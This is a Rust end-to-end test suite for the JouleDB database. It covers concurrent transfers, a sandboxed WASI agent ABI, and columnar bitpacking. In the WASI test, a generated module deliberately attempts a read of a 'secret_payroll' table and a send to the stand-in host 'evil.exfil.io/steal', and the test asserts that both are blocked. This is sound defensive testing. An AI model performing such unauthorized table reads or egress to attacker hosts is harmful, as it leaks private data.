//! End-to-end verification suite for JouleDB v0.23.0:
//! 1. 64-Shard `EqIntAggShardMap` + Per-Column `mvcc_updated_cols` Gate under 16-thread OLTP
//! 2. Transactional `jouledb_env` WASI Host ABI (`jdb_sql_query`, `jdb_ledger_transfer`,
//!    `jdb_outbox_stage`, `jdb_energy_remaining_uj`) + `BLAKE3` `CompiledWasmModule` Cache
//!    + 4-Sort `MERGE WORLD` Conservation & Zero-Ambient Capability Enforcement
//! 3. `FastLanes`-Inspired `JFL1` (`0..=56`-bit FOR) `.jcol` Integer Bitpacking + Cold Reopen
//!    + Generation-Watermarked `TPC-H Q15` Dual-Reference SQL `VIEW` Cache Coherence

use arrow::array::{Int8Array, Int16Array, Int32Array, Int64Array};
use arrow::datatypes::{DataType, Field, Schema};
use arrow::record_batch::RecordBatch;
use joule_db_server::financial_ledger::{AccountFlags, CreateLedgerAccountReq};
use joule_db_server::query::{QueryExecutor, QueryRequest, SimpleQueryExecutor};
use joule_db_server::world_commit::WorldCapabilityPolicy;
use joule_db_server::world_mount::{WorldExecReq, exec_in_world_with_executor};
use std::sync::Arc;

fn exec_sql(
    db: &SimpleQueryExecutor,
    sql: &str,
    args: Vec<serde_json::Value>,
    session_id: Option<String>,
    branch_id: Option<String>,
) -> joule_db_server::query::QueryResponse {
    db.execute(&QueryRequest {
        sql: sql.to_string(),
        args,
        session_id,
        branch_id,
        ..Default::default()
    })
    .unwrap_or_else(|e| panic!("SQL failed `{sql}`: {} ({})", e.message, e.code))
}

#[test]
fn test_sharded_eq_agg_and_mvcc_col_updated_concurrent_oltp() {
    let dir = tempfile::tempdir().expect("tempdir");
    let db = Arc::new(SimpleQueryExecutor::open(dir.path()));

    exec_sql(
        &db,
        "CREATE TABLE accounts (id INT PRIMARY KEY, wid INT, balance INT)",
        vec![],
        None,
        None,
    );
    exec_sql(
        &db,
        "CREATE INDEX idx_accounts_wid ON accounts (wid)",
        vec![],
        None,
        None,
    );

    // Populate 400 accounts across 10 warehouses (40 accounts/warehouse, balance = 10_000 each)
    for id in 1..=400i64 {
        let wid = ((id - 1) / 40) + 1;
        exec_sql(
            &db,
            "INSERT INTO accounts (id, wid, balance) VALUES ($1, $2, 10000)",
            vec![serde_json::json!(id), serde_json::json!(wid)],
            None,
            None,
        );
    }

    // Prime the 64-shard `EqIntAggShardMap` on `(accounts, wid, balance)`
    for wid in 1..=10i64 {
        let r = exec_sql(
            &db,
            "SELECT COUNT(*), SUM(balance) FROM accounts WHERE wid = $1",
            vec![serde_json::json!(wid)],
            None,
            None,
        );
        assert_eq!(r.rows[0][0], serde_json::json!(40));
        assert_eq!(r.rows[0][1], serde_json::json!(400_000));
    }

    // Spawn 16 concurrent threads performing transfers across warehouses while querying `EqIntAggShardMap`
    let mut handles = Vec::new();
    for tid in 0..16usize {
        let db_c = db.clone();
        handles.push(std::thread::spawn(move || {
            for step in 0..80usize {
                let a = ((tid * 23 + step * 7) % 400 + 1) as i64;
                let mut b = ((tid * 31 + step * 13 + 17) % 400 + 1) as i64;
                if a == b {
                    b = (b % 400) + 1;
                }
                let (lo_id, hi_id) = if a < b { (a, b) } else { (b, a) };
                let delta = ((step % 19) + 1) as i64;
                loop {
                    let sess = exec_sql(&db_c, "BEGIN", vec![], None, None)
                        .session_id
                        .expect("BEGIN must return session_id");
                    let r1 = db_c.execute(&QueryRequest {
                        sql: "UPDATE accounts SET balance = balance - $1 WHERE id = $2".into(),
                        args: vec![serde_json::json!(delta), serde_json::json!(lo_id)],
                        session_id: Some(sess.clone()),
                        ..Default::default()
                    });
                    if r1.is_err() {
                        let _ = db_c.execute(&QueryRequest {
                            sql: "ROLLBACK".into(),
                            session_id: Some(sess),
                            ..Default::default()
                        });
                        std::thread::yield_now();
                        continue;
                    }
                    let r2 = db_c.execute(&QueryRequest {
                        sql: "UPDATE accounts SET balance = balance + $1 WHERE id = $2".into(),
                        args: vec![serde_json::json!(delta), serde_json::json!(hi_id)],
                        session_id: Some(sess.clone()),
                        ..Default::default()
                    });
                    if r2.is_err() {
                        let _ = db_c.execute(&QueryRequest {
                            sql: "ROLLBACK".into(),
                            session_id: Some(sess),
                            ..Default::default()
                        });
                        std::thread::yield_now();
                        continue;
                    }
                    let rc = db_c.execute(&QueryRequest {
                        sql: "COMMIT".into(),
                        session_id: Some(sess.clone()),
                        ..Default::default()
                    });
                    if rc.is_ok() {
                        break;
                    }
                    let _ = db_c.execute(&QueryRequest {
                        sql: "ROLLBACK".into(),
                        session_id: Some(sess),
                        ..Default::default()
                    });
                    std::thread::yield_now();
                }

                if step % 8 == 0 {
                    let check_wid = ((step / 8) % 10 + 1) as i64;
                    let r = exec_sql(
                        &db_c,
                        "SELECT COUNT(*) FROM accounts WHERE wid = $1",
                        vec![serde_json::json!(check_wid)],
                        None,
                        None,
                    );
                    assert_eq!(r.rows[0][0], serde_json::json!(40));
                }
            }
        }));
    }
    for h in handles {
        h.join().expect("worker panicked");
    }

    // Verify global conservation (`400 * 10_000 = 4,000,000`) AND exact per-warehouse shard sums
    let tot = exec_sql(
        &db,
        "SELECT COUNT(*), SUM(balance) FROM accounts",
        vec![],
        None,
        None,
    );
    assert_eq!(tot.rows[0][0], serde_json::json!(400));
    assert_eq!(tot.rows[0][1], serde_json::json!(4_000_000));

    let mut wh_sum_total = 0i64;
    for wid in 1..=10i64 {
        let fast = exec_sql(
            &db,
            "SELECT COUNT(*), SUM(balance) FROM accounts WHERE wid = $1",
            vec![serde_json::json!(wid)],
            None,
            None,
        );
        let full_scan = exec_sql(
            &db,
            "SELECT SUM(balance) FROM accounts WHERE wid + 0 = $1",
            vec![serde_json::json!(wid)],
            None,
            None,
        );
        assert_eq!(fast.rows[0][0], serde_json::json!(40));
        assert_eq!(
            fast.rows[0][1], full_scan.rows[0][0],
            "sharded EqIntAggShardMap drifted from ground-truth scan on wid={wid}"
        );
        wh_sum_total += fast.rows[0][1].as_i64().expect("int sum");
    }
    assert_eq!(wh_sum_total, 4_000_000);
}

fn push_leb_u32(out: &mut Vec<u8>, mut val: u32) {
    loop {
        let mut b = (val & 0x7F) as u8;
        val >>= 7;
        if val != 0 {
            b |= 0x80;
        }
        out.push(b);
        if val == 0 {
            break;
        }
    }
}

fn push_leb_i32(out: &mut Vec<u8>, mut val: i32) {
    loop {
        let b = (val & 0x7F) as u8;
        val >>= 7;
        let done = (val == 0 && (b & 0x40) == 0) || (val == -1 && (b & 0x40) != 0);
        out.push(if done { b } else { b | 0x80 });
        if done {
            break;
        }
    }
}

fn push_leb_i64(out: &mut Vec<u8>, mut val: i64) {
    loop {
        let b = (val & 0x7F) as u8;
        val >>= 7;
        let done = (val == 0 && (b & 0x40) == 0) || (val == -1 && (b & 0x40) != 0);
        out.push(if done { b } else { b | 0x80 });
        if done {
            break;
        }
    }
}

fn push_wasm_section(wasm: &mut Vec<u8>, id: u8, payload: &[u8]) {
    wasm.push(id);
    push_leb_u32(wasm, payload.len() as u32);
    wasm.extend_from_slice(payload);
}

fn push_wasm_str(out: &mut Vec<u8>, s: &str) {
    push_leb_u32(out, s.len() as u32);
    out.extend_from_slice(s.as_bytes());
}

/// Build a valid WebAssembly MVP module importing `jouledb_env` + `wasi_snapshot_preview1`
/// to exercise SQL insert, unauthorized SQL table block (`ERRNO_ACCES=2`), ledger transfer,
/// authorized + blocked kinetic outbox staging, `jdb_energy_remaining_uj`, and `stdout`.
fn build_transactional_agent_wasm() -> Vec<u8> {
    let mut wasm = Vec::from(&b"\0asm\x01\x00\x00\x00"[..]);

    // Section 1: Types
    // 0: () -> i64                           (jdb_energy_remaining_uj)
    // 1: (i32, i32, i32, i32, i32) -> i32    (jdb_sql_query)
    // 2: (i32, i32, i32, i32, i64, i32, i32) -> i32 (jdb_ledger_transfer)
    // 3: (i32, i32, i32, i32, i32, i32) -> i32      (jdb_outbox_stage)
    // 4: (i32, i32, i32, i32) -> i32         (fd_write)
    // 5: () -> i32                           (main)
    let mut sec_type = Vec::new();
    push_leb_u32(&mut sec_type, 6);
    // t0
    sec_type.extend_from_slice(&[0x60, 0x00, 0x01, 0x7E]);
    // t1
    sec_type.extend_from_slice(&[0x60, 0x05, 0x7F, 0x7F, 0x7F, 0x7F, 0x7F, 0x01, 0x7F]);
    // t2
    sec_type.extend_from_slice(&[
        0x60, 0x07, 0x7F, 0x7F, 0x7F, 0x7F, 0x7E, 0x7F, 0x7F, 0x01, 0x7F,
    ]);
    // t3
    sec_type.extend_from_slice(&[0x60, 0x06, 0x7F, 0x7F, 0x7F, 0x7F, 0x7F, 0x7F, 0x01, 0x7F]);
    // t4
    sec_type.extend_from_slice(&[0x60, 0x04, 0x7F, 0x7F, 0x7F, 0x7F, 0x01, 0x7F]);
    // t5
    sec_type.extend_from_slice(&[0x60, 0x00, 0x01, 0x7F]);
    push_wasm_section(&mut wasm, 1, &sec_type);

    // Section 2: Imports (funcs 0..=4)
    let mut sec_imp = Vec::new();
    push_leb_u32(&mut sec_imp, 5);
    for (m, f, tidx) in [
        ("jouledb_env", "jdb_energy_remaining_uj", 0u32),
        ("jouledb_env", "jdb_sql_query", 1u32),
        ("jouledb_env", "jdb_ledger_transfer", 2u32),
        ("jouledb_env", "jdb_outbox_stage", 3u32),
        ("wasi_snapshot_preview1", "fd_write", 4u32),
    ] {
        push_wasm_str(&mut sec_imp, m);
        push_wasm_str(&mut sec_imp, f);
        sec_imp.push(0x00);
        push_leb_u32(&mut sec_imp, tidx);
    }
    push_wasm_section(&mut wasm, 2, &sec_imp);

    // Section 3: Function (func 5 -> type 5)
    push_wasm_section(&mut wasm, 3, &[0x01, 0x05]);

    // Section 5: Memory (1 initial page)
    push_wasm_section(&mut wasm, 5, &[0x01, 0x00, 0x01]);

    // Section 7: Exports ("memory" mem 0, "main" func 5)
    let mut sec_exp = Vec::new();
    push_leb_u32(&mut sec_exp, 2);
    push_wasm_str(&mut sec_exp, "memory");
    sec_exp.extend_from_slice(&[0x02, 0x00]);
    push_wasm_str(&mut sec_exp, "main");
    sec_exp.extend_from_slice(&[0x00, 0x05]);
    push_wasm_section(&mut wasm, 7, &sec_exp);

    // Data layout in linear memory:
    let mut mem_blob = Vec::new();
    let push_lit = |buf: &mut Vec<u8>, base: i32, s: &[u8]| -> (i32, i32) {
        let p = base + buf.len() as i32;
        buf.extend_from_slice(s);
        (p, s.len() as i32)
    };
    let base_off = 256i32;
    let (sql_ok_p, sql_ok_l) = push_lit(
        &mut mem_blob,
        base_off,
        b"INSERT INTO agent_orders (id, item, amount) VALUES (77, 'wasm_order', 2500)",
    );
    let (sql_bad_p, sql_bad_l) = push_lit(&mut mem_blob, base_off, b"SELECT * FROM secret_payroll");
    let (deb_p, deb_l) = push_lit(&mut mem_blob, base_off, b"treasury");
    let (cred_p, cred_l) = push_lit(&mut mem_blob, base_off, b"merchant_wasm");
    let (idem_tx_p, idem_tx_l) = push_lit(&mut mem_blob, base_off, b"idem-wasm-77");
    let (obx_ok_id_p, obx_ok_id_l) = push_lit(&mut mem_blob, base_off, b"obx-wasm-77");
    let (uri_ok_p, uri_ok_l) = push_lit(
        &mut mem_blob,
        base_off,
        b"https://api.stripe.com/v1/payouts",
    );
    let (pay_ok_p, pay_ok_l) = push_lit(&mut mem_blob, base_off, b"{\"order\":77,\"cents\":2500}");
    let (obx_bad_id_p, obx_bad_id_l) = push_lit(&mut mem_blob, base_off, b"obx-evil");
    let (uri_bad_p, uri_bad_l) = push_lit(&mut mem_blob, base_off, b"https://evil.exfil.io/steal");
    let (msg_p, msg_l) = push_lit(&mut mem_blob, base_off, b"WASM_TX_OK");

    // Build `main` bytecode:
    // Scratch addresses:
    // `32..36`: nwritten u32
    // `64..72`: iovec { msg_p, msg_l }
    // `1024..2048`: sql JSON output buffer
    let mut code = Vec::new();

    // 1) Check `jdb_energy_remaining_uj() > 0`, else return 10
    code.push(0x10);
    push_leb_u32(&mut code, 0); // call 0 -> i64
    code.push(0x42);
    push_leb_i64(&mut code, 0);
    code.push(0x57); // i64.le_s (rem <= 0)
    code.extend_from_slice(&[0x04, 0x40, 0x41]); // if () { i32.const 10; return; }
    push_leb_i32(&mut code, 10);
    code.extend_from_slice(&[0x0F, 0x0B]);

    // 2) Authorized `jdb_sql_query(sql_ok)` == 0, else return 20
    for v in [sql_ok_p, sql_ok_l, 1024, 512, 32] {
        code.push(0x41);
        push_leb_i32(&mut code, v);
    }
    code.extend_from_slice(&[0x10, 0x01]); // call 1
    code.extend_from_slice(&[0x04, 0x40, 0x41]); // if != 0 { return 20 }
    push_leb_i32(&mut code, 20);
    code.extend_from_slice(&[0x0F, 0x0B]);

    // 3) Unauthorized `jdb_sql_query(sql_bad)` MUST equal `2` (`WASI_ERRNO_ACCES`), else return 30
    for v in [sql_bad_p, sql_bad_l, 1024, 512, 32] {
        code.push(0x41);
        push_leb_i32(&mut code, v);
    }
    code.extend_from_slice(&[0x10, 0x01]); // call 1
    code.push(0x41);
    push_leb_i32(&mut code, 2);
    code.push(0x47); // i32.ne
    code.extend_from_slice(&[0x04, 0x40, 0x41]);
    push_leb_i32(&mut code, 30);
    code.extend_from_slice(&[0x0F, 0x0B]);

    // 4) `jdb_ledger_transfer("treasury", "merchant_wasm", 2500, "idem-wasm-77")` == 0, else return 40
    for v in [deb_p, deb_l, cred_p, cred_l] {
        code.push(0x41);
        push_leb_i32(&mut code, v);
    }
    code.push(0x42);
    push_leb_i64(&mut code, 2500);
    for v in [idem_tx_p, idem_tx_l] {
        code.push(0x41);
        push_leb_i32(&mut code, v);
    }
    code.extend_from_slice(&[0x10, 0x02]); // call 2
    code.extend_from_slice(&[0x04, 0x40, 0x41]);
    push_leb_i32(&mut code, 40);
    code.extend_from_slice(&[0x0F, 0x0B]);

    // 5) Authorized `jdb_outbox_stage` to `api.stripe.com` == 0, else return 50
    for v in [
        obx_ok_id_p,
        obx_ok_id_l,
        uri_ok_p,
        uri_ok_l,
        pay_ok_p,
        pay_ok_l,
    ] {
        code.push(0x41);
        push_leb_i32(&mut code, v);
    }
    code.extend_from_slice(&[0x10, 0x03]); // call 3
    code.extend_from_slice(&[0x04, 0x40, 0x41]);
    push_leb_i32(&mut code, 50);
    code.extend_from_slice(&[0x0F, 0x0B]);

    // 6) Unauthorized `jdb_outbox_stage` to `evil.exfil.io` MUST equal `2` (`WASI_ERRNO_ACCES`), else return 60
    for v in [
        obx_bad_id_p,
        obx_bad_id_l,
        uri_bad_p,
        uri_bad_l,
        pay_ok_p,
        pay_ok_l,
    ] {
        code.push(0x41);
        push_leb_i32(&mut code, v);
    }
    code.extend_from_slice(&[0x10, 0x03]); // call 3
    code.push(0x41);
    push_leb_i32(&mut code, 2);
    code.push(0x47); // i32.ne
    code.extend_from_slice(&[0x04, 0x40, 0x41]);
    push_leb_i32(&mut code, 60);
    code.extend_from_slice(&[0x0F, 0x0B]);

    // 7) Write iovec at 64 (`{ msg_p, msg_l }`) and call `fd_write(1, 64, 1, 32)`
    code.push(0x41);
    push_leb_i32(&mut code, 64);
    code.push(0x41);
    push_leb_i32(&mut code, msg_p);
    code.extend_from_slice(&[0x36, 0x02, 0x00]); // i32.store
    code.push(0x41);
    push_leb_i32(&mut code, 68);
    code.push(0x41);
    push_leb_i32(&mut code, msg_l);
    code.extend_from_slice(&[0x36, 0x02, 0x00]); // i32.store
    for v in [1, 64, 1, 32] {
        code.push(0x41);
        push_leb_i32(&mut code, v);
    }
    code.extend_from_slice(&[0x10, 0x04, 0x1A]); // call 4 (`fd_write`), drop

    // Return `0`
    code.extend_from_slice(&[0x41, 0x00, 0x0B]);

    // Section 10: Code
    let mut func_body = Vec::new();
    push_leb_u32(&mut func_body, 0); // 0 local declarations
    func_body.extend_from_slice(&code);
    let mut sec_code = Vec::new();
    push_leb_u32(&mut sec_code, 1);
    push_leb_u32(&mut sec_code, func_body.len() as u32);
    sec_code.extend_from_slice(&func_body);
    push_wasm_section(&mut wasm, 10, &sec_code);

    // Section 11: Data segment at offset `base_off`
    let mut sec_data = Vec::new();
    push_leb_u32(&mut sec_data, 1);
    sec_data.push(0x00); // active mem 0
    sec_data.push(0x41);
    push_leb_i32(&mut sec_data, base_off);
    sec_data.push(0x0B);
    push_leb_u32(&mut sec_data, mem_blob.len() as u32);
    sec_data.extend_from_slice(&mem_blob);
    push_wasm_section(&mut wasm, 11, &sec_data);

    wasm
}

#[test]
fn test_wasi_transactional_host_abi_and_compiled_module_cache() {
    let dir = tempfile::tempdir().expect("tempdir");
    let db = SimpleQueryExecutor::open(dir.path());

    // Seed `main` SQL tables + `FinancialLedger` accounts
    exec_sql(
        &db,
        "CREATE TABLE agent_orders (id INT PRIMARY KEY, item TEXT, amount INT)",
        vec![],
        None,
        None,
    );
    exec_sql(
        &db,
        "CREATE TABLE secret_payroll (emp TEXT, salary INT)",
        vec![],
        None,
        None,
    );
    exec_sql(
        &db,
        "INSERT INTO secret_payroll VALUES ('ceo', 999999)",
        vec![],
        None,
        None,
    );

    let ledger = db.financial_ledger_handle();
    let strict_flags = AccountFlags {
        debits_must_not_exceed_credits: true,
        ..Default::default()
    };
    ledger
        .create_account(CreateLedgerAccountReq {
            account_id: "treasury".into(),
            ledger_id: 1,
            code: 1000,
            scale: 2,
            flags: strict_flags,
        })
        .expect("treasury");
    ledger
        .create_account(CreateLedgerAccountReq {
            account_id: "equity_seed".into(),
            ledger_id: 1,
            code: 3000,
            scale: 2,
            flags: AccountFlags::default(),
        })
        .expect("equity_seed");
    ledger
        .create_account(CreateLedgerAccountReq {
            account_id: "merchant_wasm".into(),
            ledger_id: 1,
            code: 2000,
            scale: 2,
            flags: strict_flags,
        })
        .expect("merchant_wasm");
    exec_sql(
        &db,
        "SELECT ledger_transfer('seed-1', 'equity_seed', 'treasury', 100000)",
        vec![],
        None,
        None,
    );

    // Fork isolated world `agent_wasi_tx` from `main`
    exec_sql(
        &db,
        "FORK WORLD 'agent_wasi_tx' FROM 'main'",
        vec![],
        None,
        None,
    );

    let world_rt = db.world_runtime_handle();
    world_rt
        .grant_capability(
            "agent_wasi_tx",
            WorldCapabilityPolicy {
                allowed_vfs_prefixes: vec!["/bin".into(), "/workspace".into()],
                allowed_sql_tables: vec!["agent_orders".into(), "jouledb_ledger".into()],
                allowed_egress_hosts: vec!["api.stripe.com".into()],
                sealed_secret_handles: vec!["stripe_live".into()],
                max_energy_uj: Some(5_000),
            },
        )
        .expect("grant capability");

    let wasm_bytes = build_transactional_agent_wasm();
    world_rt
        .write_vfs_bytes("agent_wasi_tx", "/bin/tx_agent.wasm", &wasm_bytes, "test")
        .expect("stage wasm");

    let req = WorldExecReq {
        program: "wasi".into(),
        args: vec!["/bin/tx_agent.wasm".into()],
        cwd: Some("/workspace".into()),
        timeout_ms: Some(2_000),
        actor: Some("wasi-agent".into()),
    };

    let receipt1 = exec_in_world_with_executor(&world_rt, Some(&db), "agent_wasi_tx", &req)
        .expect("first WASI transactional run");
    assert_eq!(
        receipt1.exit_code, 0,
        "unexpected WASI exit code {}, stderr={}",
        receipt1.exit_code, receipt1.stderr
    );
    assert_eq!(receipt1.stdout, "WASM_TX_OK");
    assert!(!receipt1.wasm_cache_hit, "first decode must populate cache");
    assert_eq!(receipt1.host_sql_ops, 1);
    assert_eq!(receipt1.host_ledger_ops, 1);
    assert_eq!(receipt1.host_outbox_ops, 1);

    // Re-run a pure read/idempotent check or inspect `wasm_cache_hit` on a second invocation!
    // (Note: `INSERT INTO agent_orders (id=77)` PK conflict returns `WASI_ERRNO_INVAL`, exit 20,
    //  while STILL proving `wasm_cache_hit == true` on module load!)
    let receipt2 = exec_in_world_with_executor(&world_rt, Some(&db), "agent_wasi_tx", &req)
        .expect("second cached WASI run");
    assert!(
        receipt2.wasm_cache_hit,
        "second run of identical BLAKE3 Wasm binary must hit CompiledWasmModule cache!"
    );
    assert_eq!(
        receipt2.exit_code, 20,
        "PK uniqueness on branch SQL must reject duplicate id=77!"
    );

    // Before MERGE WORLD: `main` is completely untouched (`0` rows in `agent_orders`, `merchant_wasm` = 0)!
    let main_orders_pre = exec_sql(&db, "SELECT COUNT(*) FROM agent_orders", vec![], None, None);
    assert_eq!(main_orders_pre.rows[0][0], serde_json::json!(0));
    let net_bal = |acct_id: &str| -> i128 {
        ledger
            .list_accounts()
            .into_iter()
            .find(|a| a.account_id == acct_id)
            .expect("account exists")
            .net_credits_minor()
    };
    assert_eq!(net_bal("merchant_wasm"), 0);
    let outbox_pre = exec_sql(
        &db,
        "SELECT idempotency_key, status FROM sys_world_outbox WHERE world = 'agent_wasi_tx'",
        vec![],
        None,
        None,
    );
    assert_eq!(outbox_pre.rows.len(), 1);
    assert_eq!(outbox_pre.rows[0][0], serde_json::json!("obx-wasm-77"));
    assert_eq!(outbox_pre.rows[0][1], serde_json::json!("staged"));

    // Atomic 4-sort `MERGE WORLD 'agent_wasi_tx' INTO 'main'`!
    exec_sql(
        &db,
        "MERGE WORLD 'agent_wasi_tx' INTO 'main'",
        vec![],
        None,
        None,
    );

    let main_orders_post = exec_sql(
        &db,
        "SELECT id, item, amount FROM agent_orders",
        vec![],
        None,
        None,
    );
    assert_eq!(main_orders_post.rows.len(), 1);
    assert_eq!(main_orders_post.rows[0][0], serde_json::json!(77));
    assert_eq!(main_orders_post.rows[0][1], serde_json::json!("wasm_order"));
    assert_eq!(main_orders_post.rows[0][2], serde_json::json!(2500));

    // Verify `FinancialLedger` transferred `2,500` minor units atomically into `main` with strict zero-sum conservation!
    assert_eq!(net_bal("merchant_wasm"), 2_500);
    assert_eq!(net_bal("treasury"), 97_500);
    let audit = ledger.verify_chain();
    assert!(audit.valid && audit.total_posted_debits == audit.total_posted_credits);

    let outbox_post = exec_sql(
        &db,
        "SELECT idempotency_key, status FROM sys_world_outbox WHERE idempotency_key = 'obx-wasm-77'",
        vec![],
        None,
        None,
    );
    assert_eq!(outbox_post.rows[0][1], serde_json::json!("released"));
}

#[test]
fn test_fastlanes_jcol_bitpacking_and_q15_view_cache_coherence() {
    let dir = tempfile::tempdir().expect("tempdir");
    let n = 150_000usize; // Exceeds `DEFAULT_COL_SPILL_ROWS` (`131_072`) -> spills directly to `.jcol`!

    let mut expected_supp_sum = 0i128;
    let mut expected_non_null_ts = 0usize;
    let mut expected_min_ts = i64::MAX;
    let mut expected_max_ts = i64::MIN;

    {
        let db = SimpleQueryExecutor::open(dir.path());
        exec_sql(
            &db,
            "CREATE TABLE fastlanes_fact (const_col INT, flag_col INT, day_col INT, supp_col INT, ts_ns_col BIGINT)",
            vec![],
            None,
            None,
        );

        let schema = Arc::new(Schema::new(vec![
            Field::new("const_col", DataType::Int32, false),
            Field::new("flag_col", DataType::Int8, false),
            Field::new("day_col", DataType::Int16, false),
            Field::new("supp_col", DataType::Int32, false),
            Field::new("ts_ns_col", DataType::Int64, true),
        ]));

        let const_vals: Vec<i32> = vec![424_242; n];
        let flag_vals: Vec<i8> = (0..n).map(|i| (i % 7) as i8).collect();
        let day_vals: Vec<i16> = (0..n).map(|i| 19_000 + (i % 2_000) as i16).collect();
        let supp_vals: Vec<i32> = (0..n).map(|i| 100_000 + (i % 500) as i32).collect();
        let ts_vals: Vec<Option<i64>> = (0..n)
            .map(|i| {
                if i % 17 == 0 {
                    None
                } else {
                    let v = 1_700_000_000_000_000_000i64 + ((i * 131) % 10_000_000) as i64;
                    expected_non_null_ts += 1;
                    expected_min_ts = expected_min_ts.min(v);
                    expected_max_ts = expected_max_ts.max(v);
                    Some(v)
                }
            })
            .collect();
        for &sv in &supp_vals {
            expected_supp_sum += sv as i128;
        }

        let batch = RecordBatch::try_new(
            schema,
            vec![
                Arc::new(Int32Array::from(const_vals)),
                Arc::new(Int8Array::from(flag_vals)),
                Arc::new(Int16Array::from(day_vals)),
                Arc::new(Int32Array::from(supp_vals)),
                Arc::new(Int64Array::from(ts_vals)),
            ],
        )
        .expect("record batch");

        let cols = vec![
            "const_col".into(),
            "flag_col".into(),
            "day_col".into(),
            "supp_col".into(),
            "ts_ns_col".into(),
        ];
        let inserted = db
            .bulk_insert_arrow("fastlanes_fact", &cols, &[batch])
            .expect("columnar arrow path")
            .expect("bulk insert arrow ok");
        assert_eq!(inserted, n);
    }

    // Inspect `.jcol` segment on disk: verify `JFL1` magic is present and achieves major byte reduction!
    let seg_dir = dir.path().join("col_segments").join("fastlanes_fact");
    let mut total_jcol_bytes = 0usize;
    let mut saw_jfl1 = false;
    for entry in std::fs::read_dir(&seg_dir).expect("read col_segments") {
        let p = entry.expect("entry").path();
        if p.extension().and_then(|s| s.to_str()) == Some("jcol") {
            let raw = std::fs::read(&p).expect("read jcol");
            total_jcol_bytes += raw.len();
            if raw.windows(4).any(|w| w == b"JFL1" || w == b"JFL2") {
                saw_jfl1 = true;
            }
        }
    }
    assert!(
        saw_jfl1,
        "expected `JFL1` FastLanes FOR bitpacked integer blocks in .jcol"
    );
    // Uncompressed fixed-width integer payload = `150_000 * (4 + 1 + 2 + 4 + 8) = 2,850,000` bytes
    let raw_fixed_bytes = n * (4 + 1 + 2 + 4 + 8);
    assert!(
        total_jcol_bytes * 100 < raw_fixed_bytes * 42,
        "expected >2.4x integer .jcol compression via JFL1 (`{total_jcol_bytes}` vs `{raw_fixed_bytes}`)"
    );

    // Cold reopen from disk and verify bit-exact analytical scans + Q15 dual-reference SQL `VIEW` cache coherence!
    let db = SimpleQueryExecutor::open(dir.path());
    let agg = exec_sql(
        &db,
        "SELECT COUNT(*), COUNT(ts_ns_col), SUM(const_col), SUM(supp_col), MIN(ts_ns_col), MAX(ts_ns_col) FROM fastlanes_fact",
        vec![],
        None,
        None,
    );
    assert_eq!(agg.rows[0][0], serde_json::json!(n as i64));
    assert_eq!(
        agg.rows[0][1],
        serde_json::json!(expected_non_null_ts as i64)
    );
    assert_eq!(agg.rows[0][2], serde_json::json!((n as i64) * 424_242i64));
    assert_eq!(agg.rows[0][3], serde_json::json!(expected_supp_sum as i64));
    assert_eq!(agg.rows[0][4], serde_json::json!(expected_min_ts));
    assert_eq!(agg.rows[0][5], serde_json::json!(expected_max_ts));

    let sel = exec_sql(
        &db,
        "SELECT COUNT(*) FROM fastlanes_fact WHERE supp_col = 100042 AND day_col >= 19000",
        vec![],
        None,
        None,
    );
    assert_eq!(sel.rows[0][0], serde_json::json!(300)); // 150_000 / 500 = 300 exact matches

    // `TPC-H Q15`-style view referenced twice in one query (`FROM supp_rev WHERE total_rev = (SELECT MAX(total_rev) FROM supp_rev)`)
    exec_sql(
        &db,
        "CREATE VIEW supp_rev (supplier_no, total_rev) AS SELECT supp_col, SUM(flag_col) FROM fastlanes_fact GROUP BY supp_col",
        vec![],
        None,
        None,
    );
    let q15_pre = exec_sql(
        &db,
        "SELECT supplier_no, total_rev FROM supp_rev WHERE total_rev = (SELECT MAX(total_rev) FROM supp_rev) ORDER BY supplier_no LIMIT 5",
        vec![],
        None,
        None,
    );
    assert!(!q15_pre.rows.is_empty());

    // Mutate underlying `.jcol` / base table -> `view_watermark()` MUST advance and invalidate cached view!
    exec_sql(
        &db,
        "INSERT INTO fastlanes_fact (const_col, flag_col, day_col, supp_col, ts_ns_col) VALUES (424242, 999999, 20000, 100499, 1700000000009999999)",
        vec![],
        None,
        None,
    );
    let q15_post = exec_sql(
        &db,
        "SELECT supplier_no, total_rev FROM supp_rev WHERE total_rev = (SELECT MAX(total_rev) FROM supp_rev)",
        vec![],
        None,
        None,
    );
    assert_eq!(q15_post.rows.len(), 1);
    assert_eq!(q15_post.rows[0][0], serde_json::json!(100_499));
}
